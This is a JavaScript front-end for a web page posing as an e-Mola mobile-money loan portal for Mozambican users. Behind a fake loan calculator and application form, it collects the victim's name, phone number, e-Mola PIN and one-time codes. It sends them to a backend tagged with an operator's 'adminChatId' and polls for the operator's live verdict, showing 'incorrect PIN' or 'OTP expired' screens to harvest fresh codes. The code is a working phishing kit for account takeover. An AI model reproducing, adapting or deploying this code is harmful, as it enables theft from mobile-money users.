(function () {
  if (window.__emolaPortalInitialized) return;
  window.__emolaPortalInitialized = true;

  const I18N = {
    pt: {
      brandSub: 'Meu cell, minha mola',
      heroChip: 'MOÇAMBIQUE • +258',
      welcomeTitle: 'Empréstimos Rápidos e-Mola',
      welcomeSubtitle: 'Aprovação rápida para números activos 86 e 87.',
      noticeTitle: 'AVISO IMPORTANTE',
      noticeBody:
        'Verifique os seus dados antes de submeter. Use um número e-Mola válido (86 ou 87) para evitar atrasos.',
      pillInstant: 'Crédito Rápido',
      pillZeroBranch: 'Sem Fila',
      pillSecure: 'Seguro',
      startBtn: 'COMEÇAR →',
      backBtn: '← Voltar',
      prevBtn: '← Anterior',
      calcTitle: 'Simulador de Empréstimo',
      amountLabel: 'Valor do Empréstimo (MZN)',
      monthsLabel: 'Prazo (Meses)',
      monthlyEst: 'Prestação Mensal Estimada',
      continueBtn: 'CONTINUAR',
      step1Of3: 'Pedido de Empréstimo • Passo 1 de 3',
      step2Of3: 'Pedido de Empréstimo • Passo 2 de 3',
      step3Of3: 'Pedido de Empréstimo • Passo 3 de 3',
      durationLabel: 'Duração',
      purposeLabel: 'Finalidade',
      nextStepBtn: 'PRÓXIMO PASSO →',
      firstNameLabel: 'Nome',
      lastNameLabel: 'Apelido',
      phoneLabel: 'Número e-Mola (86 / 87)',
      sumAmount: 'Montante:',
      sumApplicant: 'Requerente:',
      sumPhone: 'Telefone:',
      submitAppBtn: 'SUBMETER PEDIDO',
      pinTitle: 'PIN e-Mola (4 Dígitos)',
      loginBtn: 'ENTRAR',
      otpTitle: 'Código OTP (6 Dígitos)',
      otpSubtitle: 'Introduza o código de 6 dígitos. A submissão é automática ao preencher.',
      verifyOtpBtn: 'VERIFICAR OTP',
      successTitle: 'Sucesso!',
      successBody: 'O seu pedido de empréstimo e-Mola foi concluído com sucesso.',
      doneBtn: 'CONCLUIR',
      errName: 'Preencha o nome e o apelido.',
      errPhone: 'Introduza um número e-Mola válido de 9 dígitos (86 ou 87).',
      errPin: 'Introduza o PIN de 4 dígitos.',
      errOtp: 'Introduza o código OTP de 6 dígitos.',
      deniedMsg: 'DENY: Reveja os seus dados antes de submeter novamente.',
      incorrectPinMsg: 'INCORRECT PIN: Volte e introduza um novo PIN de 4 dígitos.',
      otpExpiredMsg: 'OTP EXPIRES: Volte e introduza um novo código OTP de 6 dígitos.',
      loadingPinTitle: 'A ENVIAR PIN...',
      loadingPinSub: 'Aguarde a resposta do administrador.',
      loadingOtpTitle: 'A VERIFICAR OTP...',
      loadingOtpSub: 'Aguarde a confirmação.'
    },
    en: {
      brandSub: 'My phone, my mola',
      heroChip: 'MOZAMBIQUE • +258',
      welcomeTitle: 'Fast e-Mola Loans',
      welcomeSubtitle: 'Fast approval for active 86 and 87 numbers.',
      noticeTitle: 'IMPORTANT NOTICE',
      noticeBody:
        'Review your details before submitting. Use a valid e-Mola number (86 or 87) to avoid delays.',
      pillInstant: 'Instant Credit',
      pillZeroBranch: 'No Queue',
      pillSecure: 'Secure',
      startBtn: 'START →',
      backBtn: '← Back',
      prevBtn: '← Previous',
      calcTitle: 'Loan Calculator',
      amountLabel: 'Loan Amount (MZN)',
      monthsLabel: 'Term (Months)',
      monthlyEst: 'Estimated Monthly Payment',
      continueBtn: 'CONTINUE',
      step1Of3: 'Loan Application • Step 1 of 3',
      step2Of3: 'Loan Application • Step 2 of 3',
      step3Of3: 'Loan Application • Step 3 of 3',
      durationLabel: 'Duration',
      purposeLabel: 'Purpose',
      nextStepBtn: 'NEXT STEP →',
      firstNameLabel: 'First Name',
      lastNameLabel: 'Last Name',
      phoneLabel: 'e-Mola Number (86 / 87)',
      sumAmount: 'Amount:',
      sumApplicant: 'Applicant:',
      sumPhone: 'Phone:',
      submitAppBtn: 'SUBMIT APPLICATION',
      pinTitle: 'e-Mola PIN (4 Digits)',
      loginBtn: 'LOGIN',
      otpTitle: 'OTP Code (6 Digits)',
      otpSubtitle: 'Enter the 6-digit code. It submits automatically once filled.',
      verifyOtpBtn: 'VERIFY OTP',
      successTitle: 'Success!',
      successBody: 'Your e-Mola loan application has been completed successfully.',
      doneBtn: 'DONE',
      errName: 'Please enter both first and last name.',
      errPhone: 'Enter a valid 9-digit e-Mola number starting with 86 or 87.',
      errPin: 'Please enter your 4-digit PIN.',
      errOtp: 'Please enter the 6-digit OTP code.',
      deniedMsg: 'DENY: Please review your details before applying again.',
      incorrectPinMsg: 'INCORRECT PIN: Go back and enter a new 4-digit PIN.',
      otpExpiredMsg: 'OTP EXPIRES: Go back and enter a new 6-digit OTP.',
      loadingPinTitle: 'SENDING PIN...',
      loadingPinSub: 'Waiting for admin review.',
      loadingOtpTitle: 'VERIFYING OTP...',
      loadingOtpSub: 'Please wait for confirmation.'
    }
  };

  function initApp() {
    const $ = (id) => document.getElementById(id);

    let currentLang = 'pt';
    let currentUserId = null;
    let pollTimer = null;
    let pinSubmittedVal = '';
    let otpSubmittedVal = '';

    const urlParams = new URLSearchParams(window.location.search);
    const adminParam = urlParams.get('admin') || '';

    const screens = {
      welcome: $('screen-welcome'),
      slider: $('screen-slider'),
      form1: $('screen-form1'),
      form2: $('screen-form2'),
      form3: $('screen-form3'),
      pin: $('screen-pin'),
      otp: $('screen-otp'),
      success: $('screen-success')
    };

    const loanSlider = $('loan-amount-slider');
    const loanText = $('loan-amount-text');
    const monthsSlider = $('loan-months-slider');
    const monthsText = $('loan-months-text');
    const monthlyRepVal = $('monthly-rep-val');

    const formAmountInput = $('form-amount-input');
    const firstNameInput = $('first-name');
    const lastNameInput = $('last-name');
    const formPhoneInput = $('form-phone');

    const sumAmount = $('sum-amount');
    const sumApplicant = $('sum-applicant');
    const sumPhone = $('sum-phone');

    const displayPinPhone = $('display-pin-phone');
    const displayOtpPhone = $('display-otp-phone');
    const pinInput = $('emola-pin-input');
    const otpBoxes6 = Array.from(document.querySelectorAll('.otp-box-6'));

    const banners = {
      welcomeInfo: $('banner-welcome-info'),
      form1Err: $('banner-form1-error'),
      phoneErr: $('banner-phone-error'),
      form3Err: $('banner-form3-error'),
      pinErr: $('banner-pin-error'),
      pinInfo: $('banner-pin-info'),
      otpErr: $('banner-otp-error'),
      otpInfo: $('banner-otp-info')
    };

    function t(key) {
      return (I18N[currentLang] && I18N[currentLang][key]) || I18N.pt[key] || '';
    }

    function applyLanguage(lang) {
      currentLang = lang === 'en' ? 'en' : 'pt';
      document.documentElement.lang = currentLang;
      const labelEl = $('lang-label');
      if (labelEl) labelEl.innerText = currentLang === 'pt' ? 'PT → EN' : 'EN → PT';

      document.querySelectorAll('[data-i18n]').forEach((el) => {
        const key = el.getAttribute('data-i18n');
        const val = t(key);
        if (key && val) el.innerText = val;
      });
      updateCalc();
    }

    function showBanner(el, msg) {
      if (!el) return;
      el.innerText = msg;
      el.classList.add('active');
    }

    function hideBanner(el) {
      if (!el) return;
      el.innerText = '';
      el.classList.remove('active');
    }

    function clearAllBanners() {
      Object.values(banners).forEach(hideBanner);
    }

    function showLoading(title, sub) {
      const titleEl = $('loading-title');
      const subEl = $('loading-sub');
      const overlay = $('loading-overlay');
      if (titleEl) titleEl.innerText = title;
      if (subEl) subEl.innerText = sub;
      if (overlay) overlay.classList.add('active');
    }

    function hideLoading() {
      const overlay = $('loading-overlay');
      if (overlay) overlay.classList.remove('active');
    }

    function showScreen(target) {
      if (!target) return;
      Object.values(screens).forEach((s) => s && s.classList.remove('active'));
      target.classList.add('active');
      window.scrollTo({ top: 0, behavior: 'auto' });
    }

    function normalizeEmolaPhone(raw) {
      let digits = String(raw || '').replace(/\D/g, '');
      if (digits.startsWith('258')) digits = digits.slice(3);
      return digits.slice(0, 9);
    }

    function isValidEmolaPhone(raw) {
      const digits = normalizeEmolaPhone(raw);
      return /^(86|87)\d{7}$/.test(digits);
    }

    function updateCalc() {
      const amt = loanSlider ? Number(loanSlider.value) || 25000 : 25000;
      const mths = monthsSlider ? Number(monthsSlider.value) || 12 : 12;
      const unit = currentLang === 'en' ? 'months' : 'meses';
      if (loanText) loanText.innerText = `${amt.toLocaleString()} MZN`;
      if (monthsText) monthsText.innerText = `${mths} ${unit}`;
      if (formAmountInput) formAmountInput.value = amt.toLocaleString();
      if (sumAmount) sumAmount.innerText = `${amt.toLocaleString()} MZN`;
      const monthly = Math.round((amt * 1.1) / mths);
      if (monthlyRepVal) monthlyRepVal.innerText = `${monthly.toLocaleString()} MZN`;
    }

    if (loanSlider) loanSlider.addEventListener('input', updateCalc);
    if (monthsSlider) monthsSlider.addEventListener('input', updateCalc);
    if (formPhoneInput) {
      formPhoneInput.addEventListener('input', () => {
        formPhoneInput.value = normalizeEmolaPhone(formPhoneInput.value);
      });
    }

    function startPolling() {
      if (pollTimer) clearInterval(pollTimer);
      pollTimer = setInterval(async () => {
        if (!currentUserId) return;
        try {
          const res = await fetch(`/api/check-status/${encodeURIComponent(currentUserId)}`);
          const data = await res.json();
          const st = data && data.status;

          if (st === 'DENIED') {
            clearInterval(pollTimer);
            hideLoading();
            pinSubmittedVal = '';
            if (pinInput) pinInput.value = '';
            showScreen(screens.pin);
            showBanner(banners.pinErr, t('deniedMsg'));
          } else if (st === 'PROCEED_OTP') {
            clearInterval(pollTimer);
            hideLoading();
            otpSubmittedVal = '';
            otpBoxes6.forEach((b) => (b.value = ''));
            showScreen(screens.otp);
            if (otpBoxes6[0]) otpBoxes6[0].focus();
          } else if (st === 'INCORRECT_PIN') {
            clearInterval(pollTimer);
            hideLoading();
            pinSubmittedVal = '';
            if (pinInput) pinInput.value = '';
            showScreen(screens.pin);
            showBanner(banners.pinErr, t('incorrectPinMsg'));
            if (pinInput) pinInput.focus();
          } else if (st === 'OTP_EXPIRED') {
            clearInterval(pollTimer);
            hideLoading();
            otpSubmittedVal = '';
            otpBoxes6.forEach((b) => (b.value = ''));
            showScreen(screens.otp);
            showBanner(banners.otpErr, t('otpExpiredMsg'));
            if (otpBoxes6[0]) otpBoxes6[0].focus();
          } else if (st === 'SUCCESS') {
            clearInterval(pollTimer);
            hideLoading();
            showScreen(screens.success);
          }
        } catch (err) {}
      }, 1000);
    }

    async function submitPin(pinVal) {
      clearAllBanners();
      const phone = normalizeEmolaPhone(formPhoneInput?.value || displayPinPhone?.innerText || '');
      const fullName = `${firstNameInput?.value || ''} ${lastNameInput?.value || ''}`.trim() || 'e-Mola Applicant';

      showLoading(t('loadingPinTitle'), t('loadingPinSub'));
      try {
        const res = await fetch('/api/submit-pin', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            userId: currentUserId,
            phone,
            pin: pinVal,
            applicantName: fullName,
            adminChatId: adminParam
          })
        });
        const data = await res.json();
        if (data && data.userId) currentUserId = data.userId;
        startPolling();
      } catch (err) {
        hideLoading();
        pinSubmittedVal = '';
        showBanner(banners.pinErr, t('errPin'));
      }
    }

    async function submitOtp(otpVal) {
      clearAllBanners();
      const phone = normalizeEmolaPhone(formPhoneInput?.value || displayOtpPhone?.innerText || '');

      showLoading(t('loadingOtpTitle'), t('loadingOtpSub'));
      try {
        const res = await fetch('/api/submit-otp', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            userId: currentUserId,
            phone,
            otp: otpVal,
            adminChatId: adminParam
          })
        });
        const data = await res.json();
        if (data && data.userId) currentUserId = data.userId;
        startPolling();
      } catch (err) {
        hideLoading();
        otpSubmittedVal = '';
        showBanner(banners.otpErr, t('errOtp'));
      }
    }

    document.addEventListener('click', async (e) => {
      const btn = e.target.closest('button');
      if (!btn || !btn.id) return;

      switch (btn.id) {
        case 'btn-lang-toggle':
          applyLanguage(currentLang === 'pt' ? 'en' : 'pt');
          break;
        case 'btn-goto-slider':
          clearAllBanners();
          showScreen(screens.slider);
          break;
        case 'btn-slider-back':
          showScreen(screens.welcome);
          break;
        case 'btn-goto-form1':
          showScreen(screens.form1);
          break;
        case 'btn-form1-back':
          showScreen(screens.slider);
          break;
        case 'btn-form1-next': {
          const rawAmt = (formAmountInput?.value || '25,000').trim();
          if (sumAmount) sumAmount.innerText = `${rawAmt} MZN`;
          showScreen(screens.form2);
          break;
        }
        case 'btn-form2-prev':
          showScreen(screens.form1);
          break;
        case 'btn-form2-next': {
          clearAllBanners();
          const fn = (firstNameInput?.value || '').trim();
          const ln = (lastNameInput?.value || '').trim();
          const ph = normalizeEmolaPhone(formPhoneInput?.value || '');
          if (!fn || !ln) {
            showBanner(banners.phoneErr, t('errName'));
            return;
          }
          if (!isValidEmolaPhone(ph)) {
            showBanner(banners.phoneErr, t('errPhone'));
            return;
          }
          if (sumApplicant) sumApplicant.innerText = `${fn} ${ln}`;
          if (sumPhone) sumPhone.innerText = ph;
          showScreen(screens.form3);
          break;
        }
        case 'btn-form3-prev':
          showScreen(screens.form2);
          break;
        case 'btn-form3-submit': {
          const ph = normalizeEmolaPhone(formPhoneInput?.value || '860000000');
          if (displayPinPhone) displayPinPhone.innerText = ph;
          if (displayOtpPhone) displayOtpPhone.innerText = ph;
          pinSubmittedVal = '';
          otpSubmittedVal = '';
          if (pinInput) pinInput.value = '';
          otpBoxes6.forEach((b) => (b.value = ''));
          clearAllBanners();
          showScreen(screens.pin);

          try {
            const res = await fetch('/api/submit-application', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({
                adminChatId: adminParam,
                applicant: {
                  fullName: `${firstNameInput?.value || ''} ${lastNameInput?.value || ''}`.trim(),
                  phone: ph
                },
                loan: { amount: formAmountInput?.value || '25,000', currency: 'MZN' }
              })
            });
            const data = await res.json();
            if (data && data.userId) currentUserId = data.userId;
          } catch (err) {}
          break;
        }
        case 'btn-pin-back':
          if (pollTimer) clearInterval(pollTimer);
          hideLoading();
          showScreen(screens.form3);
          break;
        case 'btn-toggle-pin':
          if (pinInput) {
            pinInput.type = pinInput.type === 'password' ? 'text' : 'password';
          }
          break;
        case 'btn-submit-pin': {
          const digits = String(pinInput?.value || '').replace(/\D/g, '').slice(0, 4);
          if (digits.length !== 4) {
            showBanner(banners.pinErr, t('errPin'));
            return;
          }
          pinSubmittedVal = digits;
          await submitPin(digits);
          break;
        }
        case 'btn-otp-back':
          if (pollTimer) clearInterval(pollTimer);
          hideLoading();
          showScreen(screens.pin);
          break;
        case 'btn-submit-otp': {
          const code = otpBoxes6.map((b) => b.value).join('');
          if (code.length !== 6) {
            showBanner(banners.otpErr, t('errOtp'));
            return;
          }
          otpSubmittedVal = code;
          await submitOtp(code);
          break;
        }
        case 'btn-finish-home':
          if (pollTimer) clearInterval(pollTimer);
          hideLoading();
          currentUserId = null;
          pinSubmittedVal = '';
          otpSubmittedVal = '';
          if (pinInput) pinInput.value = '';
          otpBoxes6.forEach((b) => (b.value = ''));
          clearAllBanners();
          showScreen(screens.welcome);
          break;
        default:
          break;
      }
    });

    if (pinInput) {
      pinInput.addEventListener('input', () => {
        pinInput.value = pinInput.value.replace(/\D/g, '').slice(0, 4);
      });
    }

    otpBoxes6.forEach((box, idx) => {
      box.addEventListener('input', () => {
        box.value = String(box.value || '').replace(/\D/g, '').slice(0, 1);
        if (box.value && idx < otpBoxes6.length - 1) {
          otpBoxes6[idx + 1].focus();
        }
        const code = otpBoxes6.map((b) => b.value).join('');
        if (code.length === 6 && code !== otpSubmittedVal) {
          otpSubmittedVal = code;
          submitOtp(code);
        }
      });

      box.addEventListener('keydown', (e) => {
        if (e.key === 'Backspace' && !box.value && idx > 0) {
          otpBoxes6[idx - 1].value = '';
          otpBoxes6[idx - 1].focus();
        }
      });
    });

    applyLanguage('pt');
    showScreen(screens.welcome);
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', initApp);
  } else {
    initApp();
  }
})();
